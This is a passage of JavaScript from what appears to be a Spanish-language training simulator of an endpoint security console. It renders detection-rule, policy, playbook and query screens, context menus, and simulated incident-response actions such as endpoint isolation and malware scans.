        Correlation: () => `<div class="cx-row cx-end"><span class="cx-muted">Found ${S.corr.length} results</span>${btn('cimport', 'Import')}${btn('corr-new', '+ Add Correlation', 'primary')}</div>` + table(['Last Execution', 'Modification Time', 'Name', 'Action', 'Description', 'Status'], S.corr.map((r, k) => `<tr><td>${r.last || `${r.when === 'Real Time' ? 'Real-time' : r.when} (Not Executed)`}</td><td>${esc(r.mod || '')}</td><td>${esc(r.name)}</td><td>${esc(r.act || 'Generate issue')}</td><td>${esc(r.desc || '')}</td><td>${btn(`corr|${k}`, r.on ? 'Enabled' : 'Disabled', '', `aria-pressed="${r.on}"`)}</td></tr>`)) + '<p class="cx-muted">Una correlation rule es una consulta XQL programada que crea issues. Practica las consultas en el Lab XQL.</p><button type="button" class="cx-btn" data-go="lab">Abrir el Lab XQL</button>',
      };
      return head('Detection Rules') + `<div class="cx-tabs">${Object.keys(tabs).map(t => `<button type="button" data-cx="rtab|${t}" class="${t === S.rulesTab ? 'on' : ''}" aria-pressed="${t === S.rulesTab}">${t}</button>`).join('')}</div>${tabs[S.rulesTab]()}`;
    },

    policy() {
      const e = ep(S.polTest), win = policyFor(e);
      return head('Prevention Policy Rules', 'Windows', btn('pol-new', '+ Add Policy', 'primary')) + (S.polDirty ? `<div class="cx-why cx-row"><b>Unsaved policy changes</b> Si cierras sin guardar, se pierden. ${btn('pol-save', 'Save', 'primary')}</div>` : '') + table(['#', 'Name', 'Target', 'Malware', 'Restrictions', 'Orden'], S.policies.map((p, k) => `<tr class="${p === win ? 'on' : ''}"><td>${k + 1}</td><td>${esc(p.name)}</td><td>${esc(p.target)}</td><td>${esc(p.malware)}</td><td>${esc(p.restr)}</td><td>${p.fixed ? 'Siempre al final' : `${btn(`up|${k}`, '▲', 'cx-dots', `aria-label="Subir ${esc(p.name)}" ${k ? '' : 'disabled'}`)}${btn(`down|${k}`, '▼', 'cx-dots', `aria-label="Bajar ${esc(p.name)}" ${k < S.policies.length - 2 ? '' : 'disabled'}`)}`}</td></tr>`))
        + `<section class="cx-panel"><label>Probar con el equipo <select class="cx-in" data-cx-change="poltest">${S.endpoints.filter(x => x.os_type === 'AGENT_OS_WINDOWS').map(x => `<option ${x.endpoint_name === S.polTest ? 'selected' : ''}>${x.endpoint_name}</option>`).join('')}</select></label><p aria-live="polite">${S.polTest} (grupo ${esc(e.group_names)}) recibe: <b>${esc(win.name)}</b>. Malware: ${esc(win.malware)}. Restrictions: ${esc(win.restr)}.</p></section>`;
    },

    playbook() {
      const i = issue(S.issue);
      return head('Work Plan', 'Malware Investigation and Response', btn(`play|${i.alert_id}`, S.running ? 'Run again' : 'Run', 'primary')) + `<p class="cx-muted">Issue #${i.alert_id}: ${esc(i.alert_name)} · ${esc(i.host_name || 'sin equipo')} · ${link(`case|${i.incident_id}`, `Case ID-${i.incident_id}`)}</p>${flowHTML()}`;
    },

    jobs: () => head('Jobs', `${S.jobs.length} programados`, btn('add-job', '+ New Job', 'primary')) + table(['Name', 'Trigger', 'Cuándo', 'Playbook', 'Ejecuciones', ''], S.jobs.map((j, k) => `<tr><td>${esc(j.name)}</td><td>${j.trigger}</td><td>${j.when}</td><td>${j.playbook}</td><td>${j.runs}</td><td>${btn(`run-job|${k}`, 'Run now')}</td></tr>`)),
  };

  Object.assign(SCREENS, FORMS.screens);
  Object.assign(INFO, FORMS.info);

  const gutter = text => text.split('\n').map((_, i) => i + 1).join('\n');
  const matchIoc = v => DATA.xdr_data.rows.filter(e => e.action_remote_ip === v || e.action_external_hostname === v).length;

  // ---------------------------------------------------------------- menús y cuadros de diálogo
  function menuHTML(kind, id) {
    const item = (a, l, off) => `<button type="button" role="menuitem" data-cx="${a}" ${off ? 'disabled' : ''}>${l}</button>`;
    const sub = (key, l, items, off) => `<div class="cx-sub" ${off ? `data-tip="${off}"` : ''}><button type="button" role="menuitem" aria-haspopup="menu" aria-expanded="false" data-cx="sub|${key}" ${off ? 'disabled' : ''}>${l} <span>›</span></button><div role="menu" hidden>${items.join('')}</div></div>`;
    if (FORMS.menus[kind]) return FORMS.menus[kind](id, item);
    if (kind === 'saveas') return item('bioc-fromxql', 'BIOC Rule', /\|\s*(comp|join|view)\b/.test(S.q.text)) + item('tolib', 'Query to Library') + item('tocorr', 'Correlation Rule') + item('widget', 'Widget to Library');
    if (COLS[kind] || kind === 'res') {
      const r = gridRows(kind)[id], v = cellText(kind, r, S.sel.k), short = esc(v.length > 22 ? v.slice(0, 22) + '…' : v);
      const common = '<hr>' + item('copycell', 'Copy text to clipboard') + item('copyrow', 'Copy entire row') + '<hr>' + item('cellflt|show', `Show rows with '${short}'`) + item('cellflt|hide', `Hide rows with '${short}'`);
      if (kind === 'res') return sub('rcausal', 'Investigate Causality Chain', [item('rcard|new', 'Open Card in new tab'), item('rcard', 'Open Card in same tab'), item('rtime|new', 'Open Timeline in new tab'), item('rtime', 'Open Timeline in same tab')], nodeOf(r) ? '' : 'Esta fila no tiene cadena en el simulador: es actividad normal, o la consulta no trae _time, agent_hostname y los procesos') + common;
      if (kind === 'sched') return item(`srun|${id}`, 'Simular que llegó la hora', !r.nextMs) + item(`sinst|${id}`, 'Show all instances of this query') + item(`sdel|${id}`, 'Remove') + common;
      return sub('show', 'Show results', [item(`qopen|${id}|new`, 'Open in new tab'), item(`qopen|${id}`, 'Open in same tab')]) + item(`qurl|${id}`, 'Copy query url') + item(`qlib|${id}`, 'Save query to library') + item(`qsave|${id}`, 'Save query results', r.status === 'Failed') + item(`qname|${id}`, 'Rename') + item(`qsched|${id}`, 'Schedule')
        + (r.sched ? item(`qshowsched|${id}`, 'Show Scheduled Query') : '') + item(`qinst|${id}`, 'Show all instances of this query') + item(`qdel|${id}`, 'Remove') + common;
    }
    if (kind === 'issue') {
      const i = issue(id), ch = chainOf(i), no = ch || i.cloud ? '' : 'Este issue no está unido a registros de un equipo con agente';
      const k = S.icell && fv(i, S.icell) ? S.icell : cgoName(i) ? 'cgo' : 'alert_source', v = fv(i, k), short = esc(v.length > 22 ? v.slice(0, 22) + '…' : v);
      return sub('causal', 'Investigate Causality Chain', [item(`cardnew|${id}`, 'Open Card in new tab'), item(`card|${id}`, 'Open Card in same tab'), item(`timenew|${id}`, 'Open Timeline in new tab', !ch), item(`time|${id}`, 'Open Timeline in same tab', !ch)], no)
        + sub('status', 'Change Status', ['New', 'In Progress', 'Resolved'].map(s => item(`istatus|${id}|${s}`, s, s === i.status))) + sub('sev', 'Change Severity', SEV.slice(0, 4).map(s => item(`isev|${id}|${s}`, cap(s), s === i.severity)))
        + sub('iassign', 'Change Assignee', [...USERS, 'Unassigned'].map(u => item(`iassign|${id}|${u}`, u, u === i.assignee))) + sub('auto', 'Run Automation', [item(`qauto|${id}`, 'Select Automation')]) + sub('manage', 'Manage Issue', [item(`exclude|${id}`, 'Exclude Issue')])
        + item(`icase|${id}`, 'Create Case') + item(`retr|${id}`, 'Retrieve Additional Data', !ch) + sub('pivot', 'Pivots to views', [item(`case|${i.incident_id}`, `View Case ID-${i.incident_id}`)])
        + '<hr>' + item(`icopy|${id}|${k}`, 'Copy text to clipboard') + item(`irow|${id}`, 'Copy entire row') + item(`iurl|${id}`, 'Copy issue URL') + '<hr>' + item(`ishow|${id}|${k}|=`, `Show rows with '${short}'`) + item(`ishow|${id}|${k}|!=`, `Hide rows with '${short}'`)
        + (S.alt ? '<hr>' + item(`idebug|${id}`, 'Debug issue') : '');
    }
    if (kind === 'cact') { const i = issue(id); return item(`time|${id}`, 'Open Timeline') + item(`isolate|${i.host_name}`, 'Isolate Endpoint', ep(i.host_name).isolated) + item(`terminal|${i.host_name}`, 'Initiate Live Terminal') + item(`act|Malware Scan|${i.host_name}`, 'Initiate Malware Scan'); }
    if (/^(case|crow|cstatus|csev|cassign)$/.test(kind)) {
      const c = caseById(id), st = ['New', 'In Progress', 'Resolved'].map(x => item(`cst|${id}|${x}`, x, x === c.status)), sv = SEV.slice(0, 4).map(x => item(`csev|${id}|${x}`, cap(x), x === c.sev));
      const us = ['<input id="cxUs" class="cx-in" placeholder="Search user..." aria-label="Buscar usuario">', ...USERS.map(u => item(`cassign|${id}|${u}`, u, u === c.assignee)), item(`cassign|${id}|Unassigned`, 'Unassigned', c.assignee === 'Unassigned')];
      if (kind === 'cstatus') return st.join('');
      if (kind === 'csev') return sv.join('');
      if (kind === 'cassign') return us.join('');
      if (kind === 'case') return item(`copen|${id}`, 'Open in new tab') + sub('cst', 'Change Status', st) + sub('csv', 'Change Severity', sv) + item(`cassign|${id}|Tú`, 'Assign to me', c.assignee === 'Tú')
        + item(`cexcl|${id}`, 'Create Exclusion', !caseIssues(c.id).length) + item(`mscore|${id}`, 'Manage Score') + item(`cmerge|${id}`, 'Merge Cases', !S.cases.some(x => x.id !== c.id && x.status !== 'Resolved'));
      return sub('cview', 'View Case', [item(`copen|${id}`, 'Open in new tab'), item(`case|${id}`, 'Open in same tab')]) + sub('cst', 'Change Status', st) + sub('csv', 'Change Severity', sv) + sub('cas', 'Change Assignee', us)
        + item(`cstar|${id}`, c.starred ? 'Unstar Case' : 'Star Case') + item(`mscore|${id}`, 'Manage Case Score') + item(`curl|${id}`, 'Copy Case URL') + '<hr>' + item(`ccopy|${id}`, 'Copy entire row');
    }
    if (kind === 'art') {
      const [ci, k] = id.split('.'), a = ARTIFACTS[ci][k], file = !!a[2];
      return item(`aql|${id}`, 'Open in Quick Launcher') + item(`aext|${id}|VirusTotal`, 'Go to VirusTotal') + item(`aext|${id}|AutoFocus`, 'Go to AutoFocus') + item(`asearch|${id}`, file ? 'Search File On All Endpoints' : 'Search On All Endpoints')
        + item(`ahash|${id}`, 'Open Hash View', !file) + item('tab|Issues & Insights', 'View Related Alerts') + '<hr>' + item(`alist|${id}|block`, 'Add to Block list', S.blocklist.includes(a[0])) + item(`alist|${id}|allow`, 'Add to Allow list', S.allowlist.includes(a[0]));
    }
    if (kind === 'cuser') return item('tab|Issues & Insights', 'View Related Alerts');
    if (kind === 'went') { const w = S.war[id]; return item(`wnote|${id}`, w.note ? 'Unmark note' : 'Mark as note') + item(`wview|${id}`, 'View artifact in new tab') + item(`wtags|${id}`, 'Add Tags'); }
    if (kind === 'act') { const a = actById(id); return item(`adet|${id}`, 'Additional data') + item(`aarc|${id}`, a.archived ? 'Unarchive' : 'Archive') + '<hr>' + item(`acopy|${id}`, 'Copy text to clipboard') + item(`arow|${id}`, 'Copy entire row'); }
    if (kind === 'adep') { const a = actById(id); return item(`adl|${id}`, 'Download files', !(a.files && a.status === 'Completed Successfully')) + '<hr>' + item(`acopy|${id}|ep`, 'Copy text to clipboard') + item(`arow|${id}|ep`, 'Copy entire row'); }
    if (kind === 'eiso') return item(`eisoc|${id}`, 'Edit Isolation Comment') + item(`unisolate|${id}`, 'Cancel Endpoint Isolation') + '<hr>' + item(`ecopy|${id}|name`, 'Copy text to clipboard') + item(`erow|${id}`, 'Copy entire row');
    const e = ep(id), live = e.endpoint_status === 'CONNECTED', iso = e.isolated ? item(`unisolate|${id}`, 'Cancel Endpoint Isolation') : item(`isolate|${id}`, 'Isolate Endpoint');
    if (kind === 'chost') return sub('csec', '‹ Security Operations', [iso, item(`act|Malware Scan|${id}`, 'Initiate Malware Scan'), item(`eretr|${id}`, 'Retrieve Endpoint Files'), item(`terminal|${id}`, 'Initiate Live Terminal', !live)])
      + sub('cview2', '‹ Open View', [item(`eql|${id}`, 'Open in Quick Launcher'), item(`easset|${id}`, 'Open Asset View'), item(`einv|${id}`, 'Open in Asset Inventory')]) + item('tab|Issues & Insights', 'View Related Alerts');
    const k = S.icell && ECOLS[S.icell] ? S.icell : 'name', v = String(evalue(e, k) || ''), short = esc(v.length > 22 ? v.slice(0, 22) + '…' : v);
    return sub('control', 'Endpoint Control', [item(`einter|${id}`, 'Open in interactive mode'), item(`act|Perform Heartbeat|${id}`, 'Perform Heartbeat'), item(`ealias|${id}`, 'Change Endpoint Alias'), item(`act|Upgrade Agent Version|${id}`, 'Upgrade Agent Version'), item(`act|Retrieve Support File|${id}`, 'Retrieve Support File'),
      item(`act|Collect Detailed Host Firewall Logs|${id}`, 'Collect Detailed Host Firewall Logs'), item(`eproxy|${id}`, 'Set Agent Proxy'), item(`euninst|${id}`, 'Uninstall Agent', e.endpoint_status === 'UNINSTALLED'), item(`edel|${id}`, 'Delete Endpoint'), item(`ecap|${id}`, 'Disable Capabilities')])
      + sub('secops', 'Security Operations', [item(`eretr|${id}`, 'Retrieve Endpoint Files'), item(`act|Malware Scan|${id}`, 'Initiate Malware Scan'), item(`terminal|${id}`, 'Initiate Live Terminal', !live), iso])
      + sub('edata', 'Endpoint Data', [item(`easset|${id}`, 'Open Asset View ›'), item(`erisk|${id}`, 'Open Host Risk View ›'), item(`ecases|${id}`, 'View Cases ›'), item(`epol|${id}`, 'View Endpoint Policy'), item(`eacts|${id}`, 'View Actions'), item(`elogs|${id}`, 'View Endpoint Logs')])
      + '<hr>' + item(`ecopy|${id}|${k}`, 'Copy text to clipboard') + item(`erow|${id}`, 'Copy entire row') + '<hr>' + item(`eshow|${id}|${k}|show`, `Show rows with '${short}'`) + item(`eshow|${id}|${k}|hide`, `Hide rows with '${short}'`);
  }
  const $ = s => document.querySelector(s);
  function closeMenu() { const m = $('#cxMenu'); if (m) m.hidden = true; }
  function openMenu(kind, id, x, y, cell = 0) {
    const m = $('#cxMenu');
    if (kind === 'res' || COLS[kind]) {
      const cols = gridCols(kind);
      S.sel = { key: kind, i: Number(id), k: cols[cell] || cols[0] };
      // Se marca la fila sin redibujar, para no perder el desplazamiento horizontal de la tabla
      document.querySelectorAll('#cxMain tr[data-row]').forEach(tr => tr.classList.toggle('on', tr.dataset.row === `${kind}|${id}`));
      $('#cxFound').innerHTML = found(kind);
    }
    if (FOUND[kind] && FOUND_ON[kind] === S.screen) {
      if (kind === 'ep') S.esel = [id]; else if (kind === 'act') S.asel = [Number(id)]; else if (kind === 'eiso') S.isosel = id; else S.adsel = true;
      document.querySelectorAll('#cxMain tr[data-row]').forEach(tr => { const me = tr.dataset.row === `${kind}|${id}`; tr.classList.toggle('on', me); const c = tr.querySelector('input[type=checkbox]'); if (c) c.checked = me; });
      const f = $('#cxFound'); if (f) f.innerHTML = FOUND[kind]();
    }
    m.innerHTML = menuHTML(kind, id);
    m.hidden = false;
    const box = $('#cx').getBoundingClientRect();
    m.style.left = `${Math.max(4, Math.min(x - box.left, box.width - m.offsetWidth - 230))}px`;
    m.style.top = `${y - box.top}px`;
    m.querySelector('button').focus({ preventScroll: true });
    target();
  }
  // Con action = 'cancel' el cuadro es solo informativo y lleva un único botón
  function dialog(title, body, action, label, extra = '') {
    const d = $('#cxDlg');
    d.innerHTML = `<h2>${title}</h2>${body}<div class="cx-row cx-end">${action === 'cancel' ? '' : btn('cancel', 'Cancel')}${extra}${btn(action, label, 'primary')}</div>`;
    if (!d.open) d.showModal();
    target();
  }
  const closeDialog = () => { const d = $('#cxDlg'); if (d.open) d.close(); };
  const val = id => { const e = document.getElementById(id); return e ? e.value.trim() : ''; };

  // ---------------------------------------------------------------- acciones
  const now = () => new Date().toTimeString().slice(0, 8);
  function addAction(type, target, status, desc) { const a = { id: S.anext++, ts: Date.now(), type, target, status, desc: desc || `${type} on ${target}`, archived: false }; S.actions.unshift(a); return a; }
  function remote(type, name, done, desc) {
    const e = ep(name), on = e.endpoint_status === 'CONNECTED';
    const a = addAction(type, name, on ? 'In Progress (Sent)' : 'Pending', desc);
    if (!on) { api.toast(`${name} no está conectado: la acción queda Pending`); return a; }
    if (done) done(e);
    const state = S; // si se reinicia la consola, la acción vieja no la redibuja
    setTimeout(() => { a.status = 'Completed Successfully'; if (state === S && /^(actions|adetail)$/.test(S.screen)) render(); }, 1800);
    api.toast(`${type} enviado a ${name}`);
    return a;
  }
  function go(screen) { S.screen = screen; render(); emit(`screen:${screen}`); }

  // ---------- consultas ----------
  const pageUrl = p => `${location.href.split(/[?#]/)[0]}?${new URLSearchParams(p)}#console`;
  const copy = (text, what) => navigator.clipboard.writeText(text).then(() => api.toast(`${what} copiado`), () => api.toast('El navegador no permitió copiar'));
  function openQuery(q) { S.q = { ...blank(), name: q.name, text: q.xql, time: q.time || 'Last 24H' }; S.q.res = runXql(q.xql, S.q.time); S.flt.res = []; S.sel = null; S.screen = 'xql'; render(); emit(`open:${q.name}`); }
  function scheduleDialog(q) {
    S.toSched = q;
    dialog('New Scheduled Query', `<p>You selected '${esc(q.name)}' query to add to your scheduled queries.</p><label>Schedule Name <input id="cxQN" class="cx-in" value="${esc(q.name)}"></label><fieldset><legend>Schedule Options</legend>
      <label><input type="radio" name="cxSch" value="once"> Run one time query on a specific date <input id="cxOnce" type="datetime-local" class="cx-in" value="2026-10-15T09:00" min="2026-10-14T15:00"></label>
      <label><input type="radio" name="cxSch" value="daily" checked> Run daily at <input id="cxDaily" type="time" class="cx-in" value="00:00"></label>
      <label><input type="radio" name="cxSch" value="every"> Repeat every (horas) <input id="cxEvery" type="number" class="cx-in" min="1" max="168" value="6"></label></fieldset>`, 'do-sched', 'OK');
    emit('ask:schedule');
  }
  const causal = (screen, where) => {
    const r = gridRows('res')[S.sel.i], n = nodeOf(r), ch = CHAINS[r.agent_hostname], i = (n.issues.length ? n : ch.nodes.find(x => x.issues.length)).issues[0];
    if (where === 'new') return window.open(pageUrl({ cx: screen, issue: i, node: n.id }));
    S.issue = i; S.node = n.id; S.screen = screen; render(); emit(`row:${n.id}`);
  };
  const addWidget = () => { const q = S.q; if (!q.res || q.res.err) return api.toast('Primero ejecuta la consulta sin errores'); S.widgets.push({ name: q.name, xql: q.text, time: q.time, n: q.res.rows.length }); api.toast('Widget agregado: míralo en el Dashboard'); };
  // Al redibujar se pierde el cursor: S.q.pos recuerda dónde estaba (sin uso todavía = al final)
  function insert(text, pos = S.q.pos) {
    const at = pos === undefined ? S.q.text.length : pos;
    S.q.text = S.q.text.slice(0, at) + text + S.q.text.slice(at); S.q.pos = at + text.length; render();
    const t = $('#cxXql'); t.focus(); t.setSelectionRange(S.q.pos, S.q.pos);
  }
  const QACT = {
    xnew: () => { S.q = blank(); S.flt.res = []; go('xql'); $('#cxXql').focus(); },
    xclear: () => { S.q = blank(); S.flt.res = []; S.sel = null; render(); $('#cxXql').focus(); },
    xrun: () => {
      const q = S.q;
      if (!q.text.trim()) return api.toast('Escribe una consulta primero');
      q.name = q.name || `XQL-QUERY-${1786200 + ++seq}`;
      q.res = runXql(q.text, q.time); q.tab = 'Query Results'; S.flt.res = []; S.sel = null;
      q.view = q.res.view && q.res.view.kind === 'graph' ? 'Graph' : q.res.view ? 'Table' : q.view;
      S.queries.unshift(execution(q.name, q.text, { time: q.time })); render();
      if (!q.res.err && q.res.rows.length) emit('run-ok');
      emit('run');
    },
    xtab: t => { S.q.tab = t; render(); emit(`xtab:${t}`); }, xview: v => { S.q.view = v; render(); emit(`xview:${v}`); },
    xsched: () => S.q.text.trim() ? scheduleDialog({ name: S.q.name || `XQL-QUERY-${1786200 + ++seq}`, xql: S.q.text }) : api.toast('Escribe una consulta primero'),
    stage: i => { insert(STAGES[i][1], S.q.text.length); emit('stage'); }, field: f => { insert(f); emit('field'); }, lib: i => { const l = S.library[i]; S.q = { ...blank(), name: l.name, text: l.xql }; S.flt.res = []; render(); },
    translate: () => { S.q.spl = S.q.spl === null ? 'index=windows EventCode=4724 | stats count by target_user | sort -count' : null; render(); },
    'do-translate': () => { const r = splToXql(S.q.spl); if (r.err) return api.toast(r.err); S.q.text = r.xql; S.q.res = null; S.flt.res = []; render(); },
    saveas: el => { if (!S.q.text.trim()) return api.toast('Escribe una consulta primero'); const r = el.getBoundingClientRect(); openMenu('saveas', '', r.left, r.bottom + 4); emit('saveas'); },
    tolib: () => { dialog('Save Query to Library', `<label>Query Name <input id="cxQN" class="cx-in" value="${esc(S.q.name || 'Mi consulta')}"></label><label><input type="checkbox"> Share with others</label>`, 'do-lib', 'Save'); emit('ask:lib'); },
    'do-lib': () => { const name = val('cxQN'); if (!name) return api.toast('Escribe un nombre'); saveLib({ name, xql: S.q.text }); closeDialog(); emit('tolib'); },
    tocorr: () => { S.corr.push({ name: S.q.name || 'Sin nombre', when: 'Every 10 minutes', on: true }); api.toast('Correlation Rule creada: está en Detection Rules'); },
    widget: addWidget, wopen: i => openQuery(S.widgets[i]),
    export: () => {
      const cols = gridCols('res'), clean = t => t.replace(/[\t\r\n]+/g, ' '), a = document.createElement('a');
      a.href = URL.createObjectURL(new Blob(['\ufeff' + [cols.join('\t'), ...visible('res').map(([r]) => cols.map(c => clean(cellText('res', r, c))).join('\t'))].join('\n')], { type: 'text/tab-separated-values' }));
      a.download = `${S.q.name}.tsv`; a.click(); setTimeout(() => URL.revokeObjectURL(a.href), 1000);
    },
    unselect: () => { S.sel = null; render(); },
    unfilter: (key, n) => { S.flt[key].splice(n, 1); render(); },
    cellflt: how => { const { key, i, k } = S.sel; S.flt[key].push({ k, v: cellText(key, gridRows(key)[i], k), hide: how === 'hide' }); S.sel = null; render(); },
    copycell: () => copy(cellText(S.sel.key, gridRows(S.sel.key)[S.sel.i], S.sel.k), 'Texto'),
    copyrow: () => copy(gridCols(S.sel.key).map(k => cellText(S.sel.key, gridRows(S.sel.key)[S.sel.i], k)).join('\t'), 'Fila'),
    toxql: () => {
      const val = f => { const raw = (gridRows('res').find(r => cellText('res', r, f.k) === f.v) || {})[f.k]; return raw === null || raw === undefined ? 'null' : typeof raw === 'number' ? raw : `"${String(raw).replace(/\\/g, '\\\\').replace(/"/g, '\\"')}"`; };
      S.q.text += S.flt.res.map(f => `\n| filter ${f.k} ${f.hide ? '!=' : '='} ${val(f)}`).join('');
      S.q.res = runXql(S.q.text, S.q.time); S.flt.res = []; S.sel = null; render();
    },
    rcard: w => causal('causality', w), rtime: w => causal('timeline', w),
    qopen: (i, w) => { const q = S.queries[i]; if (w === 'new') return window.open(pageUrl({ cx: 'xql', name: q.name, q: q.xql })); openQuery(q); },
    qurl: i => copy(pageUrl({ cx: 'xql', name: S.queries[i].name, q: S.queries[i].xql }), 'Enlace'),
    qlib: i => saveLib(S.queries[i]), qsave: i => { S.queries[i].saved = 'Yes'; render(); api.toast('Resultados guardados. Agrega la columna Results Saved para verlo.'); },
    qname: i => { S.toName = S.queries[i]; dialog('Rename', `<label>Query Name <input id="cxQN" class="cx-in" value="${esc(S.toName.name)}"></label>`, 'do-name', 'Save'); emit('ask:name'); },
    'do-name': () => { const n = val('cxQN'); if (!n) return api.toast('Escribe un nombre'); S.toName.name = n; closeDialog(); render(); emit('renamed'); },
    qsched: i => scheduleDialog(S.queries[i]), qdel: i => { S.queries.splice(i, 1); S.sel = null; render(); },
    qinst: i => { S.flt.queries = [{ k: 'id', v: S.queries[i].id, hide: false }]; S.sel = null; render(); },
    qshowsched: i => { const id = S.queries[i].id; if (!S.sched.some(x => x.id === id)) return api.toast('Esa programación ya se eliminó'); S.flt.sched = [{ k: 'id', v: id, hide: false }]; S.sel = null; S.screen = 'scheduled'; render(); emit('show-sched'); },
    'do-sched': () => {
      const kind = $('#cxDlg input[name="cxSch"]:checked').value, q = S.toSched, s = { name: val('cxQN') || q.name, xql: q.xql, id: newId(), by: 'Tú', step: 0 }, now = DAY + 15 * HOUR;
      if (kind === 'once') { s.nextMs = Date.parse(`${val('cxOnce')}:00Z`); if (!(s.nextMs > now)) return api.toast('Elige una fecha posterior al 14 oct 2026, 15:00'); s.when = 'One time'; }
      if (kind === 'daily') { const [h, m] = val('cxDaily').split(':').map(Number); if (!(h >= 0)) return api.toast('Elige una hora'); s.nextMs = DAY + (h * 60 + m) * 60000; if (s.nextMs <= now) s.nextMs += 24 * HOUR; s.step = 24 * HOUR; s.when = `Daily at ${val('cxDaily')}`; }
      if (kind === 'every') { const h = Number(val('cxEvery')); if (!(h >= 1)) return api.toast('Escribe cada cuántas horas'); s.step = h * HOUR; s.nextMs = now + s.step; s.when = `Every ${h} hours`; }
      S.sched.unshift(s); closeDialog(); render(); api.toast('Programada. La verás en Scheduled Queries; en Query Center, cuando se ejecute.'); emit('scheduled');
    },
    srun: i => { const s = S.sched[i]; S.queries.unshift(execution(s.name, s.xql, { id: s.id, sched: true, ts: s.nextMs, by: s.by })); s.nextMs = s.step ? s.nextMs + s.step : null; render(); api.toast('Se ejecutó: ya aparece en Query Center'); emit('sched-run'); },
    sinst: i => { S.flt.queries = [{ k: 'id', v: S.sched[i].id, hide: false }]; S.sel = null; S.screen = 'queries'; render(); },
    sdel: i => { S.sched.splice(i, 1); S.sel = null; render(); },
    layout: key => { dialog('Layout', `<p>Marca las columnas que quieres ver.</p>${Object.entries(COLS[key]).map(([k, l]) => `<label><input type="checkbox" name="cxCol" value="${k}" ${S.cols[key].includes(k) ? 'checked' : ''}> ${l}</label>`).join('')}`, `do-layout|${key}`, 'Apply'); emit('ask:layout'); },
    'do-layout': key => { const on = [...document.querySelectorAll('#cxDlg input[name="cxCol"]:checked')].map(c => c.value); if (!on.length) return api.toast('Deja al menos una columna'); S.cols[key] = on; S.sel = null; closeDialog(); render(); emit('layout'); },
  };
  function saveLib(q) { S.library.push({ name: q.name, xql: q.xql }); api.toast('Guardada en Query Library'); }

  const ACT = {
    ...QACT, ...FORMS.actions,
    go: s => { S.sel = null; S.flt.queries = []; S.flt.sched = []; go(s); }, filter: f => { S.filter = f; render(); },
    case: id => { S.caseId = Number(id); S.tab = 'Overview'; S.screen = 'cases'; S.cview = 'split'; render(); emit(`case:${id}`); emit('case'); },
    tab: t => { S.tab = t; render(); emit(`tab:${t}`); },
    assign: () => { theCase().assignee = 'Tú'; render(); emit('assign'); },
    'star-case': () => { const c = theCase(); c.starred = !c.starred; render(); },
    issue: id => { S.ipanel = Number(id); S.iptab = 'Overview'; render(); emit('issue'); },
    ipclose: () => { S.ipanel = null; render(); }, iptab: t => { S.iptab = t; render(); emit(`iptab:${t}`); },
    istar: id => { const i = issue(id); i.starred = !i.starred; render(); },
    iassign: (id, u) => { issue(id).assignee = u; render(); emit('iassign'); },
    icase: id => { const i = issue(id), nid = Math.max(...S.cases.map(c => c.id)) + 1; S.cases.push({ id: nid, name: `'${i.alert_name}' generated by ${i.alert_source}`, sev: i.severity === 'informational' ? 'low' : i.severity, score: 30, smart: 30, upd: 0, open: 0, status: 'New', assignee: 'Unassigned', tags: [['DS', DATA_SRC[i.alert_source] || i.alert_source]] }); i.incident_id = nid; render(); api.toast(`Case ID-${nid} creado con este issue`); emit('icase'); },
    retr: id => { remote('Retrieve Additional Data', issue(id).host_name); emit('retr'); },
    icopy: (id, k) => copy(fv(issue(id), k), 'Texto'), irow: id => { const i = issue(id); copy(Object.keys(ILABEL).map(k => fv(i, k)).join('\t'), 'Fila'); }, iurl: id => copy(pageUrl({ cx: 'issues', issue: id }), 'URL del issue'),
    ishow: (id, k, op) => { S.ichips.push({ k, op, v: fv(issue(id), k) }); render(); emit(`ishow:${op}`); },
    ichipx: n => { S.ichips.splice(Number(n), 1); render(); }, ires: () => { S.ires = false; render(); }, iclear: () => { S.ichips = []; S.ires = false; render(); }, ireset: () => { S.ichips = []; S.ires = true; S.filter = 'active'; render(); }, isclear: () => { S.isel = []; render(); },
    idebug: id => { S.dbg = Number(id); debugDialog(); emit('debug'); }, dbgv: v => { S.dbgv = v; debugDialog(); },
    qauto: id => { const i = issue(id);
      dialog(`Select an Automation to run on selected issue ${i.alert_id}, "${esc(i.alert_name)}"`, `<label>Search in Everywhere <input id="cxQA" class="cx-in" type="search" placeholder="Search" aria-label="Buscar automatización"></label>
        <h4>Quick Actions (${QUICK.length})</h4><div class="cx-qa">${QUICK.map(q => btn(`qa|${q}|${id}`, q, 'cx-chip')).join('')}</div>
        <h4>Playbooks (3)</h4><div class="cx-qa">${btn(`play|${id}`, 'Malware Investigation and Response', 'cx-chip')}${btn(`qa|Endpoint Enrichment - Generic v2.1|${id}`, 'Endpoint Enrichment - Generic v2.1', 'cx-chip')}${btn(`qa|Phishing Investigation - Generic v3|${id}`, 'Phishing Investigation - Generic v3', 'cx-chip')}</div>
        <p class="cx-muted">Quick Action: una sola acción, al tiro. Playbook: un flujo de varias tareas, con condiciones y preguntas.</p>`, 'cancel', 'Close'); emit('ask:auto'); },
    qa: (q, id) => { const i = issue(id), h = i.host_name; closeDialog();
      const needHost = /Isolate|Quarantine|Restore|Malware Scan|Retrieve File|Endpoint Script|Terminate CGO/.test(q);
      if (needHost && !h) return api.toast(`${q} necesita un equipo con agente, y este issue no tiene`);
      if (q === 'Isolate Endpoint') return ACT.isolate(h);
      if (needHost) { const type = { 'Run Malware Scan': 'Malware Scan', 'Retrieve File': 'Retrieve Endpoint Files', 'Terminate CGO': `Terminate Process (${cgoName(i) || 'CGO'})` }[q] || q; remote(type, h); }
      else if (q === 'Set issue status') { i.status = 'In Progress'; api.toast('Issue en In Progress'); }
      else if (q === 'Set issue severity') { i.severity = 'high'; api.toast('Severity del issue: High'); }
      else if (q === 'Set case assignee') { caseById(i.incident_id).assignee = 'Tú'; api.toast(`Caso ID-${i.incident_id} asignado a ti`); }
      else { wpush('DBot', `${q}: ${/Slack|Teams/.test(q) ? 'mensaje enviado al canal #soc-alerts' : /Email/.test(q) ? 'resumen enviado a soc@acme.com' : /Ticket/.test(q) ? `ticket ${/Jira/.test(q) ? 'SOC-' : 'INC00'}${4100 + i.alert_id % 100} creado` : 'playbook terminado'} (issue ${i.alert_id})`, 'cmd', `!${q.replace(/\W+/g, '')}`); api.toast(`${q}: hecho. Quedó en la War Room del caso`); }
      render(); emit(`qa:${q}`); },
    cardnew: id => { window.open(pageUrl({ cx: 'causality', issue: id }), '_blank', 'noopener'); }, timenew: id => { window.open(pageUrl({ cx: 'timeline', issue: id }), '_blank', 'noopener'); },
